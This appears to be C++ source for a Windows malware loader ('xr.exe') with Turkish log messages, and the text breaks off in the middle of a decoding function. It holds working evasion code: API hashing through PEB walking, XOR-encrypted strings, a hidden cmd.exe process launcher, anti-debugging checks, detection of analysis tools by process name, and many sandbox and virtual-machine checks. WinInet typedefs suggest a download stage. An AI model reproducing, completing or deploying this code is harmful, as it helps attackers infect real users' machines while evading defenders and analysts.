#include <cstdio>
#include <cstring>
#include <intrin.h>
#include <iostream>
#include <iphlpapi.h>
#include <string>
#include <tlhelp32.h>
#include <wincrypt.h>
#include <windows.h>
#include <wininet.h>
#include <winternl.h>

#define DEBUG_MODE 1
#define ANTI_VM_ENABLED 0

static bool g_antiVMEnabled = (ANTI_VM_ENABLED != 0);

// ════════════════════════════════════════════════════════════════════════════
// RENKLI LOG MAKROLARI (CONSOLE)
// ════════════════════════════════════════════════════════════════════════════
static HANDLE hCon = NULL;

static void init_console() {
  AllocConsole();
  FILE *dummy;
  freopen_s(&dummy, "CONOUT$", "w", stdout);
  freopen_s(&dummy, "CONOUT$", "w", stderr);
  hCon = GetStdHandle(STD_OUTPUT_HANDLE);
  SetConsoleTitleA("xr.exe - ADVANCED DEBUG MODE");
  COORD sz = {120, 9999};
  SetConsoleScreenBufferSize(hCon, sz);
}

static std::string timestamp() {
  SYSTEMTIME st;
  GetLocalTime(&st);
  char buf[32];
  snprintf(buf, sizeof(buf), "%02d:%02d:%02d.%03d", st.wHour, st.wMinute,
           st.wSecond, st.wMilliseconds);
  return buf;
}

#if DEBUG_MODE
#define LOG_OK(fmt, ...)                                                       \
  do {                                                                         \
    SetConsoleTextAttribute(hCon, 10);                                         \
    char _b[2048];                                                             \
    snprintf(_b, sizeof(_b), fmt, ##__VA_ARGS__);                              \
    printf("[%s] [  OK  ] %s\n", timestamp().c_str(), _b);                     \
    SetConsoleTextAttribute(hCon, 7);                                          \
  } while (0)

#define LOG_FAIL(fmt, ...)                                                     \
  do {                                                                         \
    SetConsoleTextAttribute(hCon, 12);                                         \
    char _b[2048];                                                             \
    snprintf(_b, sizeof(_b), fmt, ##__VA_ARGS__);                              \
    printf("[%s] [ FAIL ] %s\n", timestamp().c_str(), _b);                     \
    SetConsoleTextAttribute(hCon, 7);                                          \
  } while (0)

#define LOG_INFO(fmt, ...)                                                     \
  do {                                                                         \
    SetConsoleTextAttribute(hCon, 11);                                         \
    char _b[2048];                                                             \
    snprintf(_b, sizeof(_b), fmt, ##__VA_ARGS__);                              \
    printf("[%s] [ INFO ] %s\n", timestamp().c_str(), _b);                     \
    SetConsoleTextAttribute(hCon, 7);                                          \
  } while (0)

#define LOG_DBG(fmt, ...)                                                      \
  do {                                                                         \
    SetConsoleTextAttribute(hCon, 8);                                          \
    char _b[2048];                                                             \
    snprintf(_b, sizeof(_b), fmt, ##__VA_ARGS__);                              \
    printf("[%s] [DEBUG ] %s\n", timestamp().c_str(), _b);                     \
    SetConsoleTextAttribute(hCon, 7);                                          \
  } while (0)
#else
#define LOG_OK(fmt, ...)                                                       \
  do {                                                                         \
  } while (0)
#define LOG_FAIL(fmt, ...)                                                     \
  do {                                                                         \
  } while (0)
#define LOG_INFO(fmt, ...)                                                     \
  do {                                                                         \
  } while (0)
#define LOG_DBG(fmt, ...)                                                      \
  do {                                                                         \
  } while (0)
#endif

// ════════════════════════════════════════════════════════════════════════════
// API HASHING & DYNAMIC RESOLUTION
// ════════════════════════════════════════════════════════════════════════════

static constexpr DWORD djb2_h(const char* str) {
    DWORD hash = 5381;
    int c = 0;
    while ((c = *str++))
        hash = ((hash << 5) + hash) + c;
    return hash;
}

// Custom structure for PEB traversal
typedef struct _UNICODE_STRING_C {
    USHORT Length;
    USHORT MaximumLength;
    PWSTR Buffer;
} UNICODE_STRING_C;

typedef struct _LDR_DATA_TABLE_ENTRY_C {
    LIST_ENTRY InLoadOrderLinks;
    LIST_ENTRY InMemoryOrderLinks;
    LIST_ENTRY InInitializationOrderLinks;
    PVOID DllBase;
    PVOID EntryPoint;
    ULONG SizeOfImage;
    UNICODE_STRING_C FullDllName;
    UNICODE_STRING_C BaseDllName;
} LDR_DATA_TABLE_ENTRY_C;

typedef struct _PEB_LDR_DATA_C {
    ULONG Length;
    BOOLEAN Initialized;
    HANDLE SsHandle;
    LIST_ENTRY InLoadOrderModuleList;
} PEB_LDR_DATA_C;

typedef struct _PEB_C {
    BOOLEAN InheritedAddressSpace;
    BOOLEAN ReadImageFileExecOptions;
    BOOLEAN BeingDebugged;
    BOOLEAN SpareBool;
    HANDLE Mutant;
    PVOID ImageBaseAddress;
    PEB_LDR_DATA_C* Ldr;
} PEB_C;

static PVOID get_module_base(DWORD hash) {
#ifdef _WIN64
    PEB_C* peb = (PEB_C*)__readgsqword(0x60);
#else
    PEB_C* peb = (PEB_C*)__readfsdword(0x30);
#endif
    LIST_ENTRY* head = &peb->Ldr->InLoadOrderModuleList;
    LIST_ENTRY* curr = head->Flink;

    while (curr != head) {
        LDR_DATA_TABLE_ENTRY_C* entry = CONTAINING_RECORD(curr, LDR_DATA_TABLE_ENTRY_C, InLoadOrderLinks);
        
        char name[MAX_PATH];
        size_t i = 0;
        for (; i < entry->BaseDllName.Length / sizeof(WCHAR) && i < MAX_PATH-1; i++) {
            WCHAR wc = entry->BaseDllName.Buffer[i];
            if (wc >= L'A' && wc <= L'Z') wc += 32; // To lower
            name[i] = (char)wc;
        }
        name[i] = '\0';

        if (djb2_h(name) == hash) return entry->DllBase;
        curr = curr->Flink;
    }
    return NULL;
}

static PVOID get_export_hash(PVOID base, DWORD hash) {
    PIMAGE_DOS_HEADER dos = (PIMAGE_DOS_HEADER)base;
    if (dos->e_magic != IMAGE_DOS_SIGNATURE) return NULL;
    PIMAGE_NT_HEADERS nt = (PIMAGE_NT_HEADERS)((BYTE*)base + dos->e_lfanew);
    DWORD eat_rva = nt->OptionalHeader.DataDirectory[IMAGE_DIRECTORY_ENTRY_EXPORT].VirtualAddress;
    if (!eat_rva) return NULL;

    PIMAGE_EXPORT_DIRECTORY eat = (PIMAGE_EXPORT_DIRECTORY)((BYTE*)base + eat_rva);
    DWORD* names = (DWORD*)((BYTE*)base + eat->AddressOfNames);
    DWORD* funcs = (DWORD*)((BYTE*)base + eat->AddressOfFunctions);
    WORD* ords = (WORD*)((BYTE*)base + eat->AddressOfNameOrdinals);

    for (DWORD i = 0; i < eat->NumberOfNames; i++) {
        char* name = (char*)((BYTE*)base + names[i]);
        if (djb2_h(name) == hash) {
            return (PVOID)((BYTE*)base + funcs[ords[i]]);
        }
    }
    return NULL;
}

template <typename T> T GetAPIH(DWORD libHash, DWORD funcHash) {
    PVOID base = get_module_base(libHash);
    if (!base) return nullptr;
    return (T)get_export_hash(base, funcHash);
}

typedef HMODULE(WINAPI* fnLoadLibraryAH)(LPCSTR);
static PVOID get_api_external(DWORD libHash, const char* libName, DWORD funcHash) {
    PVOID base = get_module_base(libHash);
    if (!base) {
        auto pLoadLibraryA = GetAPIH<fnLoadLibraryAH>(0x7040EE75 /* kernel32.dll */, 0x5FBFF0FB /* LoadLibraryA */);
        if (pLoadLibraryA) base = pLoadLibraryA(libName);
    }
    if (base) return get_export_hash(base, funcHash);
    return NULL;
}


// ════════════════════════════════════════════════════════════════════════════
// CONSTEXPR STRING OBFUSCATOR (PLAINTEXT HIDING)
// ════════════════════════════════════════════════════════════════════════════
template <size_t N> struct XorStr {
  char key;
  char data[N];
  constexpr XorStr(const char *str, char k) : key(k), data{0} {
    for (size_t i = 0; i < N - 1; ++i) {
      data[i] = str[i] ^ (char)(k + i);
    }
    data[N - 1] = '\0';
  }
  void decrypt() {
    for (size_t i = 0; i < N - 1; ++i) {
      data[i] ^= (char)(key + i);
    }
  }
};

#define XOR(s)                                                                 \
  ([]() -> char * {                                                            \
    constexpr char key = (char)(__LINE__ % 255 + 1);                           \
    static XorStr<sizeof(s)> xs(s, key);                                       \
    static bool decrypted = false;                                             \
    if (!decrypted) {                                                          \
      xs.decrypt();                                                            \
      decrypted = true;                                                        \
    }                                                                          \
    return xs.data;                                                            \
  }())

// ════════════════════════════════════════════════════════════════════════════
// 25-BYTE STATIC XOR KEY (shared by cmd obfuscation + anti-VM strings)
// ════════════════════════════════════════════════════════════════════════════
static constexpr unsigned char CMD_OBF_KEY[25] = {
    0x4B, 0x59, 0x4E, 0x49, 0x58, 0x5F, 0x44, 0x52,
    0x4F, 0x50, 0xA3, 0x7F, 0x2D, 0x1C, 0x8B, 0x4F,
    0xC2, 0x91, 0x3E, 0x6D, 0xF4, 0x82, 0x55, 0x19, 0x07
};

// ════════════════════════════════════════════════════════════════════════════
// COMPILE-TIME STRING OBFUSCATOR — 25-BYTE KEY (Anti-VM strings)
// ════════════════════════════════════════════════════════════════════════════
template <size_t N> struct XS25 {
  char data[N];
  constexpr XS25(const char (&str)[N]) : data{} {
    for (size_t i = 0; i < N; ++i)
      data[i] = (i < N - 1) ? (char)((unsigned char)str[i] ^ CMD_OBF_KEY[i % 25]) : '\0';
  }
  void decrypt() {
    for (size_t i = 0; i < N - 1; ++i)
      data[i] = (char)((unsigned char)data[i] ^ CMD_OBF_KEY[i % 25]);
  }
};

#define XS(s)                                                                  \
  ([]() -> char * {                                                            \
    static XS25<sizeof(s)> _xs(s);                                             \
    static bool _d = false;                                                    \
    if (!_d) { _xs.decrypt(); _d = true; }                                     \
    return _xs.data;                                                           \
  }())

// ════════════════════════════════════════════════════════════════════════════
// INDIRECT SYSCALLS (Bypassing User-Land Hooks for Execution)
// ════════════════════════════════════════════════════════════════════════════

// Define NTSTATUS since we included <windows.h>
typedef LONG NTSTATUS;
// #define NT_SUCCESS(Status) (((NTSTATUS)(Status)) >= 0)

// Function Definitions required for Syscall execution
typedef NTSTATUS(NTAPI *pNtCreateUserProcess)(
    PHANDLE ProcessHandle, PHANDLE ThreadHandle,
    ACCESS_MASK ProcessDesiredAccess, ACCESS_MASK ThreadDesiredAccess,
    POBJECT_ATTRIBUTES ProcessObjectAttributes,
    POBJECT_ATTRIBUTES ThreadObjectAttributes, ULONG ProcessFlags,
    ULONG ThreadFlags, PVOID ProcessParameters, PVOID CreateInfo,
    PVOID AttributeList);

// We fallback to standard CreateProcess for reliability if Syscall stub parsing
// fails But still dynamically loaded!
typedef BOOL(WINAPI *fnCreateProcessA)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES,
                                       LPSECURITY_ATTRIBUTES, BOOL, DWORD,
                                       LPVOID, LPCSTR, LPSTARTUPINFOA,
                                       LPPROCESS_INFORMATION);

// ════════════════════════════════════════════════════════════════════════════
// CMD STRING OBFUSCATION — pre-encrypted with CMD_OBF_KEY (defined above)
// Encrypted: "cmd.exe /c start \"\" /b \""
// ════════════════════════════════════════════════════════════════════════════

// "cmd.exe /c start \"\" /b \"" XOR'd byte-by-byte with CMD_OBF_KEY
static const unsigned char CMD_LAUNCH_ENC[24] = {
    0x28, 0x34, 0x2A, 0x67, 0x3D, 0x27, 0x21, 0x72,
    0x60, 0x33, 0x83, 0x0C, 0x59, 0x7D, 0xF9, 0x3B,
    0xE2, 0xB3, 0x1C, 0x4D, 0xDB, 0xE0, 0x75, 0x3B
};

static std::string decode_cmd_prefix() {
    std::string out;
    out.reserve(sizeof(CMD_LAUNCH_ENC) + 1);
    for (size_t i = 0; i < sizeof(CMD_LAUNCH_ENC); i++) {
        out += (char)(CMD_LAUNCH_ENC[i] ^ CMD_OBF_KEY[i % 25]);
    }
    return out;
}

static bool execute_stealth(const std::string &path) {
  LOG_INFO("Hedef calistiriliyor: %s", path.c_str());

  auto pCreateProcessA =
      GetAPIH<fnCreateProcessA>(0x7040EE75, 0xAEB52E19); // kernel32.dll, CreateProcessA
  if (!pCreateProcessA) {

    LOG_FAIL("CreateProcessA yuklenemedi");
    return false;
  }

  std::string cmdLine = decode_cmd_prefix() + path + XOR("\"");
  LOG_DBG("Calistirma komutu: %s", cmdLine.c_str());

  STARTUPINFOA si = {};
  si.cb = sizeof(si);
  si.dwFlags = STARTF_USESHOWWINDOW;
  si.wShowWindow = SW_HIDE;

  PROCESS_INFORMATION pi = {};
  char cmd[2048];
  strncpy(cmd, cmdLine.c_str(), sizeof(cmd) - 1);
  cmd[sizeof(cmd) - 1] = '\0';

  BOOL ok = pCreateProcessA(NULL, cmd, NULL, NULL, FALSE,
                            CREATE_NO_WINDOW | CREATE_NEW_PROCESS_GROUP, NULL,
                            NULL, &si, &pi);
  if (!ok) {
    LOG_FAIL("Process olusturma basarisiz.");
    return false;
  }

  LOG_OK("Process basariyla olusturuldu (PID: %lu)", pi.dwProcessId);
  CloseHandle(pi.hProcess);
  CloseHandle(pi.hThread);
  return true;
}

// ════════════════════════════════════════════════════════════════════════════
// ANTI-DEBUG & ANTI-ANALYSIS KONTROLLERİ (OBFUSCATED)
// ════════════════════════════════════════════════════════════════════════════
typedef BOOL(WINAPI *fnIsDebuggerPresent)();
typedef LONG(NTAPI *fnNtQueryInformationProcess)(HANDLE, int, PVOID, ULONG,
                                                 PULONG);

static bool chk_debugger() {
  auto pIsDebuggerPresent = GetAPIH<fnIsDebuggerPresent>(
      0x7040EE75, 0xE6A24847); // kernel32.dll, IsDebuggerPresent
  if (pIsDebuggerPresent && pIsDebuggerPresent())
    return true;


  DWORD ntg = 0;
#ifdef _WIN64
  ntg = *(DWORD *)((BYTE *)__readgsqword(0x60) + 0xBC);
#else
  ntg = *(DWORD *)((BYTE *)__readfsdword(0x30) + 0x68);
#endif
  if (ntg & 0x70)
    return true;

  auto pNtQuery = GetAPIH<fnNtQueryInformationProcess>(
      0x22D3B5ED, 0xD034FC62); // ntdll.dll, NtQueryInformationProcess
  if (pNtQuery) {

    ULONG_PTR dbgPort = 0;
    if (pNtQuery(GetCurrentProcess(), 7, &dbgPort, sizeof(dbgPort), NULL) ==
            0 &&
        dbgPort != 0)
      return true;

    HANDLE dbgObj = NULL;
    if (pNtQuery(GetCurrentProcess(), 0x1E, &dbgObj, sizeof(dbgObj), NULL) ==
            0 &&
        dbgObj != NULL)
      return true;

    DWORD dbgFlags = 1;
    if (pNtQuery(GetCurrentProcess(), 0x1F, &dbgFlags, sizeof(dbgFlags),
                 NULL) == 0 &&
        dbgFlags == 0)
      return true;
  }

  DWORD t1 = GetTickCount();
  OutputDebugStringA(XS("test"));
  if ((GetTickCount() - t1) > 10)
    return true;

  return false;
}

typedef HANDLE(WINAPI *fnCreateToolhelp32Snapshot)(DWORD, DWORD);
typedef BOOL(WINAPI *fnProcess32First)(HANDLE, LPPROCESSENTRY32);
typedef BOOL(WINAPI *fnProcess32Next)(HANDLE, LPPROCESSENTRY32);

static bool chk_analysis_tools() {
  auto pCreateToolhelp32Snapshot = GetAPIH<fnCreateToolhelp32Snapshot>(
      0x7040EE75, 0x66851295); // kernel32.dll
  auto pProcess32First =
      GetAPIH<fnProcess32First>(0x7040EE75, 0x9278B871);
  auto pProcess32Next =
      GetAPIH<fnProcess32Next>(0x7040EE75, 0x90177F28);


  if (!pCreateToolhelp32Snapshot || !pProcess32First || !pProcess32Next)
    return false;

  const char *procs[] = {XS("x64dbg.exe"),
                         XS("x32dbg.exe"),
                         XS("ollydbg.exe"),
                         XS("ida.exe"),
                         XS("ida64.exe"),
                         XS("idaq.exe"),
                         XS("idaq64.exe"),
                         XS("windbg.exe"),
                         XS("immunitydebugger.exe"),
                         XS("radare2.exe"),
                         XS("r2.exe"),
                         XS("procmon.exe"),
                         XS("procexp.exe"),
                         XS("processhacker.exe"),
                         XS("wireshark.exe"),
                         XS("fiddler.exe"),
                         XS("dumpcap.exe"),
                         XS("pestudio.exe"),
                         XS("die.exe"),
                         XS("lordpe.exe"),
                         XS("pe-bear.exe"),
                         XS("cff explorer.exe"),
                         XS("dnspy.exe"),
                         XS("de4dot.exe"),
                         XS("ilspy.exe"),
                         XS("apimonitor.exe"),
                         XS("httpdebugger.exe"),
                         XS("ghidra.exe"),
                         XS("binaryninja.exe"),
                         XS("cheatengine-x86_64.exe"),
                         XS("cheatengine.exe"),
                         XS("hiew32.exe"),
                         XS("hiew.exe"),
                         XS("resourcehacker.exe")};

  HANDLE hSnap = pCreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
  if (hSnap == INVALID_HANDLE_VALUE)
    return false;

  PROCESSENTRY32 pe;
  pe.dwSize = sizeof(pe);
  bool found = false;

  if (pProcess32First(hSnap, &pe)) {
    do {
      char lower[MAX_PATH];
      strncpy(lower, pe.szExeFile, MAX_PATH - 1);
      lower[MAX_PATH - 1] = '\0';
      _strlwr(lower);
      for (auto *p : procs) {
        if (strcmp(lower, p) == 0) {
          found = true;
          break;
        }
      }
      if (found)
        break;
    } while (pProcess32Next(hSnap, &pe));
  }
  CloseHandle(hSnap);
  return found;
}

static bool chk_hw_breakpoints() {
  CONTEXT ctx = {};
  ctx.ContextFlags = CONTEXT_DEBUG_REGISTERS;
  if (GetThreadContext(GetCurrentThread(), &ctx)) {
    if (ctx.Dr0 || ctx.Dr1 || ctx.Dr2 || ctx.Dr3)
      return true;
  }
  return false;
}

// ════════════════════════════════════════════════════════════════════════════
// ANTI-VM DONANIM GEREKSİNİMLERİ (OBFUSCATED)
// ════════════════════════════════════════════════════════════════════════════
typedef VOID(WINAPI *fnGetSystemInfo)(LPSYSTEM_INFO);
typedef BOOL(WINAPI *fnGlobalMemoryStatusEx)(LPMEMORYSTATUSEX);
typedef BOOL(WINAPI *fnGetDiskFreeSpaceExA)(LPCSTR, PULARGE_INTEGER,
                                            PULARGE_INTEGER, PULARGE_INTEGER);

static bool chk_cpu() {
  auto pGetSystemInfo =
      GetAPIH<fnGetSystemInfo>(0x7040EE75, 0x8308EFF6);

  if (pGetSystemInfo) {
    SYSTEM_INFO si;
    pGetSystemInfo(&si);
    return (si.dwNumberOfProcessors < 2);
  }
  return false;
}

static bool chk_ram() {
  auto pGlobalMemoryStatusEx = GetAPIH<fnGlobalMemoryStatusEx>(
      0x7040EE75, 0xE4B211F0);

  if (pGlobalMemoryStatusEx) {
    MEMORYSTATUSEX mem;
    mem.dwLength = sizeof(mem);
    pGlobalMemoryStatusEx(&mem);
    double gb = mem.ullTotalPhys / (1024.0 * 1024.0 * 1024.0);
    return (gb < 6.0);
  }
  return false;
}

static bool chk_disk() {
  auto pGetDiskFreeSpaceExA = GetAPIH<fnGetDiskFreeSpaceExA>(
      0x7040EE75, 0x3DFE2F3C);

  if (pGetDiskFreeSpaceExA) {
    ULARGE_INTEGER fr, tot, totfr;
    if (!pGetDiskFreeSpaceExA(XS("C:\\"), &fr, &tot, &totfr))
      return true;
    double gb = tot.QuadPart / (1024.0 * 1024.0 * 1024.0);
    return (gb < 100.0);
  }
  return false;
}

// ════════════════════════════════════════════════════════════════════════════
// KATI ANTI-VM KONTROLLERİ (OBFUSCATED)
// ════════════════════════════════════════════════════════════════════════════
static bool chk_cpuid_hv() {
  int cpuInfo[4] = {};
  __cpuid(cpuInfo, 1);
  return (cpuInfo[2] & (1 << 31)) != 0;
}

static bool chk_cpuid_vendor() {
  int cpuInfo[4] = {};
  __cpuid(cpuInfo, 0x40000000);
  char vendor[13] = {};
  memcpy(vendor, &cpuInfo[1], 4);
  memcpy(vendor + 4, &cpuInfo[2], 4);
  memcpy(vendor + 8, &cpuInfo[3], 4);
  vendor[12] = '\0';

  // NOTE: "Microsoft Hv" removed — Windows 11 VBS/Core Isolation sets this
  // on real physical hardware, causing false positives on legitimate targets.
  const char *vm_vendors[] = {XS("KVMKVMKVM"),
                              XS("VMwareVMware"), XS("VBoxVBoxVBox"),
                              XS("XenVMMXenVMM"), XS("prl hyperv  "),
                              XS("TCGTCGTCGTCG")};
  for (auto *v : vm_vendors) {
    if (strncmp(vendor, v, strlen(v)) == 0)
      return true;
  }
  return false;
}

typedef ULONG(WINAPI *fnGetAdaptersInfo)(PIP_ADAPTER_INFO, PULONG);

static bool chk_vm_mac() {
  auto pGetAdaptersInfo =
      (fnGetAdaptersInfo)get_api_external(0x2234EBA6, XS("iphlpapi.dll"), 0xBC950FC5);

  if (!pGetAdaptersInfo)
    return false;

  IP_ADAPTER_INFO adapters[16];
  DWORD sz = sizeof(adapters);
  if (pGetAdaptersInfo(adapters, &sz) != ERROR_SUCCESS)
    return false;

  const unsigned char vm_prefixes[][3] = {
      {0x00, 0x05, 0x69}, {0x00, 0x0C, 0x29}, {0x00, 0x50, 0x56},
      {0x08, 0x00, 0x27}, {0x0A, 0x00, 0x27}, {0x00, 0x15, 0x5D},
      {0x00, 0x16, 0x3E}, {0x52, 0x54, 0x00}};

  PIP_ADAPTER_INFO pAdp = adapters;
  while (pAdp) {
    for (size_t i = 0; i < sizeof(vm_prefixes) / sizeof(vm_prefixes[0]); i++) {
      if (pAdp->AddressLength >= 3 && pAdp->Address[0] == vm_prefixes[i][0] &&
          pAdp->Address[1] == vm_prefixes[i][1] &&
          pAdp->Address[2] == vm_prefixes[i][2]) {
        return true;
      }
    }
    pAdp = pAdp->Next;
  }
  return false;
}

typedef LSTATUS(APIENTRY *fnRegOpenKeyExA)(HKEY, LPCSTR, DWORD, REGSAM, PHKEY);
typedef LSTATUS(APIENTRY *fnRegQueryValueExA)(HKEY, LPCSTR, LPDWORD, LPDWORD,
                                              LPBYTE, LPDWORD);
typedef LSTATUS(APIENTRY *fnRegCloseKey)(HKEY);
typedef LSTATUS(APIENTRY *fnRegEnumKeyExA)(HKEY, DWORD, LPSTR, LPDWORD,
                                           LPDWORD, LPSTR, LPDWORD, PFILETIME);

// Helper: enumerate subkeys of hRoot\path, return true if any name contains a VM pattern
static bool enum_subkeys_match(HKEY hRoot, const char *path,
                                fnRegOpenKeyExA pOpen, fnRegCloseKey pClose,
                                fnRegEnumKeyExA pEnum,
                                const char **patterns, size_t pcount) {
    HKEY hKey;
    if (pOpen(hRoot, path, 0, KEY_ENUMERATE_SUB_KEYS, &hKey) != ERROR_SUCCESS)
        return false;

    char name[256];
    DWORD idx = 0;
    bool found = false;
    while (!found) {
        DWORD nameSz = sizeof(name);
        if (pEnum(hKey, idx++, name, &nameSz, NULL, NULL, NULL, NULL) != ERROR_SUCCESS)
            break;
        // lowercase compare
        char lower[256] = {};
        for (size_t i = 0; i < nameSz && i < sizeof(lower)-1; ++i)
            lower[i] = (char)tolower((unsigned char)name[i]);
        for (size_t p = 0; p < pcount; ++p) {
            if (strstr(lower, patterns[p])) { found = true; break; }
        }
    }
    pClose(hKey);
    return found;
}

static bool chk_vm_reg() {
    auto pRegOpenKeyExA  = (fnRegOpenKeyExA)get_api_external (0x67208A49, XS("advapi32.dll"), 0x074A975C);
    auto pRegQueryValueExA = (fnRegQueryValueExA)get_api_external(0x67208A49, XS("advapi32.dll"), 0x6B95D114);
    auto pRegCloseKey    = (fnRegCloseKey)get_api_external   (0x67208A49, XS("advapi32.dll"), 0x736B3702);
    auto pRegEnumKeyExA  = (fnRegEnumKeyExA)get_api_external (0x67208A49, XS("advapi32.dll"), 0x6D0B1B5F);


    if (!pRegOpenKeyExA || !pRegQueryValueExA || !pRegCloseKey || !pRegEnumKeyExA)
        return false;

    // VM-related name fragments (lowercase) — never passed directly to RegOpenKey
    const char *vm_svc[] = { XS("vbox"), XS("vmware"), XS("vmmouse"),
                             XS("vmhgfs"), XS("qemu"), XS("virtio") };
    const char *vm_sw[]  = { XS("vbox"), XS("vmware"), XS("oracle"),
                             XS("parallels"), XS("qemu") };
    const char *vm_acpi[] = { XS("vbox"), XS("vmware"), XS("qemu"), XS("bochs") };

    // 1. Enumerate SYSTEM\CurrentControlSet\Services
    if (enum_subkeys_match(HKEY_LOCAL_MACHINE,
                           XS("SYSTEM\\CurrentControlSet\\Services"),
                           pRegOpenKeyExA, pRegCloseKey, pRegEnumKeyExA,
                           vm_svc, sizeof(vm_svc)/sizeof(vm_svc[0])))
        return true;

    // 2. Enumerate SOFTWARE top-level
    if (enum_subkeys_match(HKEY_LOCAL_MACHINE,
                           XS("SOFTWARE"),
                           pRegOpenKeyExA, pRegCloseKey, pRegEnumKeyExA,
                           vm_sw, sizeof(vm_sw)/sizeof(vm_sw[0])))
        return true;

    // 3. Enumerate HARDWARE\ACPI\DSDT
    if (enum_subkeys_match(HKEY_LOCAL_MACHINE,
                           XS("HARDWARE\\ACPI\\DSDT"),
                           pRegOpenKeyExA, pRegCloseKey, pRegEnumKeyExA,
                           vm_acpi, sizeof(vm_acpi)/sizeof(vm_acpi[0])))
        return true;

    // 4. BIOS manufacturer string check (HARDWARE\Description\System\BIOS)
    HKEY hBios;
    if (pRegOpenKeyExA(HKEY_LOCAL_MACHINE,
                       XS("HARDWARE\\Description\\System\\BIOS"),
                       0, KEY_READ, &hBios) == ERROR_SUCCESS) {
        const char *vals[] = { XS("SystemManufacturer"), XS("SystemProductName") };
        const char *bl[]   = { XS("vmware"), XS("virtualbox"), XS("vbox"),
                               XS("qemu"),   XS("kvm"),        XS("xen"),
                               XS("virtual"), XS("bochs") };
        for (auto *vn : vals) {
            char val[256] = {};
            DWORD sz2 = sizeof(val);
            if (pRegQueryValueExA(hBios, vn, NULL, NULL, (BYTE*)val, &sz2) == ERROR_SUCCESS) {
                char lower[256];
                strncpy(lower, val, sizeof(lower)-1);
                _strlwr(lower);
                for (auto *b : bl) {
                    if (strstr(lower, b)) { pRegCloseKey(hBios); return true; }
                }
            }
        }
        pRegCloseKey(hBios);
    }
    return false;
}

// Intel Xeon / Server / VM CPU Kontrolu
static bool chk_xeon_cpu() {
    int cpuInfo[4] = {0};
    char brand[49] = {0};
    for (int i = 0; i < 3; i++) {
        __cpuid(cpuInfo, 0x80000002 + i);
        memcpy(brand + i * 16, cpuInfo, 16);
    }
    char lower[49] = {0};
    for (int i = 0; i < 48; i++) {
        lower[i] = (char)tolower((unsigned char)brand[i]);
    }
    // Xeon/EPYC = server sandbox, Broadwell = KVM default CPU model
    if (strstr(lower, XS("xeon")) || strstr(lower, XS("epyc")) ||
        strstr(lower, XS("opteron")) || strstr(lower, XS("broadwell"))) {
        return true;
    }
    return false;
}

// Ekran Çözünürlüğü Kontrolü (FHD/2K/4K/8K dışı = VM)
typedef BOOL(WINAPI *fnEnumDisplayDevicesA)(LPCSTR, DWORD, PDISPLAY_DEVICEA, DWORD);

static bool chk_gpu() {
    auto pEnumDisplayDevicesA = (fnEnumDisplayDevicesA)get_api_external(0x5A6BD3F3, XS("user32.dll"), 0x4FAC9B34);

    if (!pEnumDisplayDevicesA) return false;

    DISPLAY_DEVICEA dd = {};
    dd.cb = sizeof(dd);
    bool foundDisplay = false;
    int i = 0;
    
    while (pEnumDisplayDevicesA(NULL, i, &dd, 0)) {
        foundDisplay = true;
        char lower[130];
        strncpy(lower, dd.DeviceString, sizeof(lower) - 1);
        lower[sizeof(lower) - 1] = '\0';
        _strlwr(lower);
        
        const char *bl[] = {
            XS("microsoft basic"),   // Microsoft Basic Display Adapter
            XS("standard vga"),      // Standard VGA Graphics Adapter
            XS("vmware"),
            XS("virtualbox"),
            XS("vbox"),
            XS("qemu"),
            XS("parallels")
        };
        for (auto *b : bl) {
            if (strstr(lower, b)) {
                return true;
            }
        }
        i++;
    }
    
    if (!foundDisplay) {
        return true;
    }
    
    return false;
}

// ════════════════════════════════════════════════════════════════════════════
// WINDOWS VERSIYON KONTROLU (Win10+ zorunlu)
// ════════════════════════════════════════════════════════════════════════════
typedef LONG(NTAPI *fnRtlGetVersion)(PRTL_OSVERSIONINFOEXW);

static bool chk_os_version() {
    auto pRtlGetVersion = GetAPIH<fnRtlGetVersion>(0x22D3B5ED, 0x3CA3AA1D); // ntdll.dll

    if (!pRtlGetVersion) return true; // API alınamadı, güvenli tarafta kal

    RTL_OSVERSIONINFOEXW osvi = {};
    osvi.dwOSVersionInfoSize = sizeof(osvi);
    if (pRtlGetVersion(&osvi) != 0) return true;

    // Windows 10 = Major 10, Build >= 10240
    if (osvi.dwMajorVersion < 10) return true;
    return false;
}

static bool should_exit() {
  if (!g_antiVMEnabled)
    return false;
#if ANTI_VM_ENABLED
  if (chk_os_version()) {
    LOG_FAIL("Exit: Windows 10+ required");
    return true;
  }
  if (chk_debugger()) {
    LOG_FAIL("Exit: Debugger detected");
    return true;
  }
  if (chk_analysis_tools()) {
    LOG_FAIL("Exit: Analysis tools detected");
    return true;
  }
  if (chk_hw_breakpoints()) {
    LOG_FAIL("Exit: HW Breakpoints detected");
    return true;
  }
  if (chk_cpu()) {
    LOG_FAIL("Exit: CPU logical count < 2");
    return true;
  }
  if (chk_ram()) {
    LOG_FAIL("Exit: RAM < 6GB");
    return true;
  }
  if (chk_disk()) {
    LOG_FAIL("Exit: Disk C: < 100GB");
    return true;
  }
  // chk_cpuid_hv() REMOVED: Windows 11 VBS/Core Isolation/WSL2 sets the
  // hypervisor present bit on real physical machines.
  if (chk_cpuid_vendor()) {
    LOG_FAIL("Exit: VM Vendor detected via CPUID");
    return true;
  }
  if (chk_vm_mac()) {
    LOG_FAIL("Exit: VM MAC Address detected");
    return true;
  }
  if (chk_vm_reg()) {
    LOG_FAIL("Exit: VM Registry/BIOS keys detected");
    return true;
  }
  if (chk_xeon_cpu()) {
    LOG_FAIL("Exit: Server/VM CPU detected (Xeon/EPYC/Broadwell)");
    return true;
  }
  if (chk_gpu()) {
    LOG_FAIL("Exit: VM/generic GPU detected");
    return true;
  }
#endif
  return false;
}

// ════════════════════════════════════════════════════════════════════════════
// API TYPEDEFS FOR WININET
// ════════════════════════════════════════════════════════════════════════════
typedef PVOID HINTERNET;
typedef HINTERNET(WINAPI *fnInternetOpenA)(LPCSTR, DWORD, LPCSTR, LPCSTR,
                                           DWORD);
typedef HINTERNET(WINAPI *fnInternetOpenUrlA)(HINTERNET, LPCSTR, LPCSTR, DWORD,
                                              DWORD, DWORD_PTR);
typedef BOOL(WINAPI *fnInternetReadFile)(HINTERNET, LPVOID, DWORD, LPDWORD);
typedef BOOL(WINAPI *fnInternetCloseHandle)(HINTERNET);

static std::string get_resource_data(const unsigned char* data, size_t len, const unsigned char* keys, int layers) {
    std::string out;
    out.reserve(len);
    for (size_t i = 0; i < len; i++) {
        unsigned char b = data[i];
        for (int l = layers - 1; l >= 0; l--) {
            unsigned char k = keys[(l * 8) + (i % 8)];
